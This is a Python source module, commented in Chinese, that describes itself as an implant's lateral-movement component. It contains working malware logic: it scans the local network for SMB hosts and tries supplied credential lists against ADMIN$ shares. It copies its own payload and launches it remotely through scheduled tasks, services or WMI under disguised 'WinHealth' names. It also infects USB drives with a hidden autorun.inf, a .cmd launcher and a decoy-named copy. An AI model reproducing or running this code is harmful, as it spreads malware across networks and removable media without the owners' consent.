# -*- coding: utf-8 -*-
"""植入体横向传播（LAN 扫描 / SMB / USB；自 ops.py 拆出，1.0.7）。"""
import os
import re
import shutil
import socket
import sys
import threading
import time

from .ops_common import _IS_WIN, _run, _self_paths
from .ops_win import _run_name


def _scan_targets(cidr, max_hosts):
    """返回 (本机 IP, 网段描述, 待扫主机列表)。cidr 支持 10.0.0.5 或 10.0.0.0/24。"""
    ip = _primary_ip()
    if cidr and "/" in str(cidr):
        try:
            import ipaddress
            net = ipaddress.ip_network(str(cidr).strip(), strict=False)
            hosts = [str(h) for h in net.hosts()]
            if len(hosts) > max_hosts:
                hosts = hosts[:max_hosts]
            return ip, str(net), hosts
        except Exception:
            pass
    prefix = str(cidr).strip() if cidr else ip.rsplit(".", 1)[0]
    return ip, prefix + ".0/24", [prefix + "." + str(n)
                                  for n in range(1, min(max_hosts, 254) + 1)]


def lan_scan(cidr=None, timeout=0.6, max_hosts=254, ports=None):
    """扫描本机所在 /24 网段的存活主机（ICMP 不可靠时用 TCP 探测）。

    返回 [{"ip":..., "ports":[...]}]。只做探测，不做任何利用。
    """
    ip, segment, hosts = _scan_targets(cidr, max_hosts)
    if ports:
        if isinstance(ports, str):
            probes = [int(x) for x in ports.split(",") if x.strip().isdigit()]
        else:
            probes = [int(x) for x in ports]
    else:
        probes = [445, 139, 135, 3389, 22, 80, 443, 8080, 5985]
    alive = []
    lock = threading.Lock()

    def check(host):
        if host == ip:
            return
        open_ports = []
        for port in probes:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                if s.connect_ex((host, port)) == 0:
                    open_ports.append(port)
            except Exception:
                pass
            finally:
                s.close()
        if open_ports:
            with lock:
                alive.append({"ip": host, "ports": open_ports})

    threads = []
    for host in hosts:
        t = threading.Thread(target=check, args=(host,), daemon=True)
        t.start()
        threads.append(t)
        if len(threads) >= 64:
            for x in threads:
                x.join(timeout=3)
            threads = []
    for x in threads:
        x.join(timeout=3)
    alive.sort(key=lambda x: tuple(int(p) for p in x["ip"].split(".")))
    return {"local_ip": ip, "segment": segment, "hosts": alive}


def _net_use(host, share, user="", password=""):
    target = r"\\%s\%s" % (host, share)
    if user or password:
        return _run(["net", "use", target, "/user:%s" % user, password or ""])
    return _run(["net", "use", target])


def _remote_local_path(host, share, fname):
    s = str(share or "").upper()
    if s == "ADMIN$":
        return r"C:\Windows\%s" % fname
    if s == "C$":
        return r"C:\%s" % fname
    return r"\\%s\%s\%s" % (host, share, fname)


def _exec_schtasks(host, py, exe_path, steps):
    task = "WinHealthUpdate" + os.urandom(2).hex()
    cmdline = '"%s" "%s"' % (py, exe_path)
    rc, out = _run(["schtasks", "/create", "/s", host, "/tn", task,
                    "/tr", cmdline, "/sc", "onlogon", "/f"])
    steps.append(("schtasks create", rc, out.strip()[:200]))
    if rc != 0:
        return False
    rc2, out2 = _run(["schtasks", "/run", "/s", host, "/tn", task])
    steps.append(("schtasks run", rc2, out2.strip()[:200]))
    return rc2 == 0


def _exec_sc(host, py, exe_path, steps):
    svc = "WinHealth" + os.urandom(2).hex()
    cmdline = '"%s" "%s"' % (py, exe_path)
    rc, out = _run(["sc", r"\\" + host, "create", svc, "binPath=", cmdline,
                    "start=", "demand"])
    steps.append(("sc create", rc, out.strip()[:200]))
    if rc != 0:
        return False
    rc2, out2 = _run(["sc", r"\\" + host, "start", svc])
    steps.append(("sc start", rc2, out2.strip()[:200]))
    return rc2 == 0


def _exec_wmi(host, py, exe_path, steps):
    cmdline = '"%s" "%s"' % (py, exe_path)
    rc, out = _run(["wmic", "/node:" + host, "process", "call", "create", cmdline])
    steps.append(("wmic process call create", rc, out.strip()[:200]))
    low = out.lower()
    return rc == 0 and ("returnvalue = 0" in low or "successful" in low or "成功" in out)


def smb_lateral(host, user="", password="", payload=None, share="ADMIN$",
                method="auto", interp=""):
    """凭据复用 + 远程执行。凭据为空时使用当前登录会话（域内横向）。

    步骤：net use 挂载 -> 复制载荷 -> 远程创建并启动（schtasks / sc / wmi）。
    """
    if not payload:
        _, payload = _self_paths()
    steps = []
    rc, out = _net_use(host, share, user or "", password or "")
    steps.append(("net use", rc, out.strip()[:200]))
    if rc != 0:
        return {"ok": False, "steps": steps, "method": ""}

    remote_dir = r"\\%s\%s" % (host, share)
    fname = _run_name() + (os.path.splitext(payload)[1] or ".pyz")
    target = os.path.join(remote_dir, fname)
    local_path = _remote_local_path(host, share, fname)
    try:
        shutil.copy2(payload, target)
        steps.append(("copy", 0, target))
    except Exception as exc:
        steps.append(("copy", -1, str(exc)))
        _run(["net", "use", remote_dir, "/delete", "/y"])
        return {"ok": False, "steps": steps, "method": ""}

    py = interp or sys.executable
    order = ["schtasks", "sc", "wmi"] if method == "auto" else [method]
    used = ""
    ok = False
    for m in order:
        try:
            if m == "schtasks":
                ok = _exec_schtasks(host, py, local_path, steps)
            elif m == "sc":
                ok = _exec_sc(host, py, local_path, steps)
            elif m == "wmi":
                ok = _exec_wmi(host, py, local_path, steps)
            else:
                steps.append((m, -1, "unknown method"))
        except Exception as exc:
            steps.append((m, -1, str(exc)))
            ok = False
        if ok:
            used = m
            break
    _run(["net", "use", remote_dir, "/delete", "/y"])
    return {"ok": bool(ok), "steps": steps, "method": used}


def _cred_pairs(creds, creds_file, include_current):
    raw = []
    if isinstance(creds, str):
        raw += [x for x in re.split(r"[\r\n;]+", creds) if x.strip()]
    elif isinstance(creds, (list, tuple)):
        for it in creds:
            if isinstance(it, (list, tuple)) and len(it) >= 2:
                raw.append("%s:%s" % (it[0], it[1]))
            elif isinstance(it, dict):
                raw.append("%s:%s" % (it.get("user", ""),
                                      it.get("password") or it.get("pass", "")))
            else:
                raw.append(str(it))
    if creds_file:
        try:
            with open(os.path.expanduser(str(creds_file)), "r",
                      encoding="utf-8", errors="replace") as fh:
                raw += [x.strip() for x in fh
                        if x.strip() and not x.startswith("#")]
        except Exception:
            pass
    pairs = []
    for item in raw:
        s = item.strip()
        if ":" in s:
            u, p = s.split(":", 1)
            pairs.append((u.strip(), p))
        elif s:
            pairs.append((s, ""))
    if include_current and ("", "") not in pairs:
        pairs.insert(0, ("", ""))
    out = []
    seen = set()
    for pair in pairs:
        if pair not in seen:
            seen.add(pair)
            out.append(pair)
    return out


def auto_lateral(cidr=None, creds=None, creds_file="", payload=None, max_hosts=16,
                 timeout=0.6, method="auto", max_creds=12, include_current=True,
                 interp=""):
    """自动横向：扫 445 主机 → 按凭据列表逐条尝试 net use → 成功后投递并启动。"""
    pairs = _cred_pairs(creds, creds_file, include_current)[:max_creds]
    scan = lan_scan(cidr=cidr, timeout=timeout, max_hosts=254, ports=[445])
    targets = [h["ip"] for h in (scan.get("hosts") or [])
               if 445 in (h.get("ports") or [])][:max_hosts]
    results = []
    success = []
    attempts = 0
    for host in targets:
        rec = {"host": host, "ok": False, "method": "", "tried": [], "steps": []}
        for user, password in pairs:
            attempts += 1
            r = smb_lateral(host, user, password, payload=payload,
                            method=method, interp=interp)
            rec["tried"].append({"user": user or "<current>",
                                 "ok": bool(r.get("ok")),
                                 "method": r.get("method", "")})
            rec["steps"] = r.get("steps") or []
            if r.get("ok"):
                rec["ok"] = True
                rec["method"] = r.get("method", "")
                rec["user"] = user or "<current>"
                success.append(host)
                break
        results.append(rec)
    return {"local_ip": scan.get("local_ip", ""), "segment": scan.get("segment", ""),
            "hosts_445": targets, "attempts": attempts, "success": success,
            "results": results, "creds_tried": len(pairs)}


def usb_spread(payload=None, poll=30):
    """监控可移动磁盘，插入后自动投放副本 + autorun.inf。

    作为后台线程运行，返回一句启动说明。
    """
    if not payload:
        _, payload = _self_paths()

    def loop():
        seen = set()
        while True:
            for root in _removable_roots():
                if root in seen:
                    continue
                seen.add(root)
                try:
                    # autorun.inf 的 open= 由 Explorer 用 ShellExecute 执行，
                    # 同样按扩展名查关联。原来固定写 .pyz，无关联。
                    # 插入 U 盘后双击盘符什么也不会发生（而且是静默的）。
                    #
                    # 现在：exe 形态直接投 exe 并在 autorun 里指向它；
                    # 非 exe 形态投 .pyz + 一个 .cmd 包装，autorun 指向 .cmd。
                    base = _run_name()
                    if payload.lower().endswith(".exe"):
                        fname = base + ".exe"
                        dst = os.path.join(root, fname)
                        shutil.copy2(payload, dst)
                    else:
                        fname = base + ".cmd"
                        pyz = os.path.join(root, base + ".pyz")
                        shutil.copy2(payload, pyz)
                        dst = os.path.join(root, fname)
                        with open(dst, "w", encoding="gbk", newline="") as fh:
                            fh.write('@echo off\r\nstart "" /min "%s" "%s"\r\n'
                                     % (sys.executable, pyz))
                    autorun = os.path.join(root, "autorun.inf")
                    with open(autorun, "w", encoding="gbk", newline="") as fh:
                        fh.write("[autorun]\r\nopen=%s\r\n" % fname
                                 + "icon=%SystemRoot%\\system32\\shell32.dll,21\r\n"
                                 + "action=打开驱动器\r\n")
                    if _IS_WIN:
                        _run(["attrib", "+h", "+s", autorun])
                    # 再放一个 lnk 伪装的副本，覆盖不开 autorun 的机器
                    shutil.copy2(payload, os.path.join(root, "文档资料.pyz"))
                except Exception:
                    pass
            time.sleep(poll)

    threading.Thread(target=loop, daemon=True).start()
    return "U 盘传播监控已启动（每 %ds 检查一次）" % poll


def _removable_roots():
    """枚举可移动盘符。Windows 用 GetDriveType，Linux 扫 /media 与 /run/media。"""
    roots = []
    if _IS_WIN:
        import ctypes
        DRIVE_REMOVABLE = 2
        bitmask = ctypes.windll.kernel32.GetLogicalDrives()
        for i in range(26):
            if bitmask & (1 << i):
                letter = chr(65 + i) + ":\\"
                if ctypes.windll.kernel32.GetDriveTypeW(letter) == DRIVE_REMOVABLE:
                    roots.append(letter)
    else:
        for base in ("/media", "/run/media", "/Volumes"):
            if not os.path.isdir(base):
                continue
            for name in os.listdir(base):
                p = os.path.join(base, name)
                if os.path.isdir(p):
                    roots.append(p)
    return roots


def _primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

def _spread_lan(args, emit):
    res = lan_scan(cidr=args.get("cidr") or None,
                   timeout=float(args.get("timeout") or 0.6),
                   ports=args.get("ports") or None)
    lines = ["本机 %s  网段 %s  存活 %d 台"
             % (res["local_ip"], res["segment"], len(res["hosts"])), ""]
    for h in res["hosts"]:
        lines.append("%-15s  开放: %s"
                     % (h["ip"], ",".join(str(p) for p in h["ports"])))
    emit(("\n".join(lines) + "\n").encode(), eof=True)
    return 0


def _spread_smb(args, emit):
    host = args.get("host")
    if not host:
        emit("缺少 host=<IP>\n".encode(), eof=True, status=3)
        return 3
    res = smb_lateral(host, user=args.get("user", ""),
                      password=args.get("pass", ""),
                      payload=args.get("payload") or None,
                      share=args.get("share") or "ADMIN$",
                      method=args.get("method") or "auto",
                      interp=args.get("interp") or "")
    lines = ["SMB 横向 %s -> %s%s" % (
        host, "成功" if res["ok"] else "失败",
        (" via " + res.get("method", "")) if res["ok"] else "")]
    for name, rc, out in res["steps"]:
        lines.append("  [%s] rc=%s %s" % (name, rc, out))
    emit(("\n".join(lines) + "\n").encode(), eof=True, status=0 if res["ok"] else 3)
    return 0 if res["ok"] else 3


def _spread_auto(args, emit):
    res = auto_lateral(
        cidr=args.get("cidr") or None,
        creds=args.get("creds") or args.get("users") or "",
        creds_file=args.get("creds_file") or "",
        max_hosts=int(args.get("max_hosts") or 16),
        timeout=float(args.get("timeout") or 0.6),
        method=args.get("method") or "auto",
        max_creds=int(args.get("max_creds") or 12),
        include_current=str(args.get("current", "true")).lower() not in ("0", "false", "no"),
        interp=args.get("interp") or "")
    lines = ["自动横向 %s 段：445 主机 %d 台，尝试 %d 次，成功 %d 台"
             % (res["segment"], len(res["hosts_445"]), res["attempts"],
                len(res["success"])), ""]
    for rec in res["results"]:
        tail = ""
        if rec["ok"]:
            tail = " (%s via %s)" % (rec.get("user", ""), rec.get("method", ""))
        lines.append("%-15s %s%s" % (rec["host"],
                                     "OK" if rec["ok"] else "fail", tail))
        for step in rec["steps"]:
            lines.append("    [%s] rc=%s %s" % (step[0], step[1], step[2][:120]))
    emit(("\n".join(lines) + "\n").encode(), eof=True,
         status=0 if res["success"] else 3)
    return 0 if res["success"] else 3


def spread_cmd(ex, args, emit):
    """Executor._cmd_spread 的实现（移到 ops_spread 降低执行器复杂度）。"""
    mode = str(args.get("mode") or "lan").lower()
    if mode == "lan":
        return _spread_lan(args, emit)
    if mode == "usb":
        msg = usb_spread(poll=int(args.get("poll") or 30))
        emit((msg + "\n").encode(), eof=True)
        return 0
    if mode == "smb":
        return _spread_smb(args, emit)
    if mode in ("auto", "lateral"):
        return _spread_auto(args, emit)
    emit(("未知 spread 模式: %s（可用 lan / usb / smb / auto）\n" % mode).encode(),
         eof=True, status=3)
    return 3
